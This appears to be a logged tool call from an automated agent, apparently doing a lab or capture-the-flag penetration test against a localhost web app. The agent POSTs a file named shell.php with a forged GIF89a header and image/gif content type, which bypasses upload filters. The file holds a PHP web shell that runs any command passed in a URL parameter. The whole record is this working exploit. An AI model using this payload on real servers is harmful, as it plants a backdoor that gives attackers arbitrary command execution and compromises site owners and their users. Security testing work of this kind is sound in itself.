# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"--BOUND\r\nContent-Disposition: form-data; name=\"userfile\"; filename=\"shell.php\"\r\nContent-Type: image/gif\r\n\r\nGIF89a\r\n\u003c?php system($_GET['cmd']); ?\u003e\r\n--BOUND--\r\n","content-type":"multipart/form-data; boundary=BOUND","method":"POST","save-packet":true,"url":"http://127.0.0.1:32863/index.php"},"identifier":"upload_php_gifheader"}
```

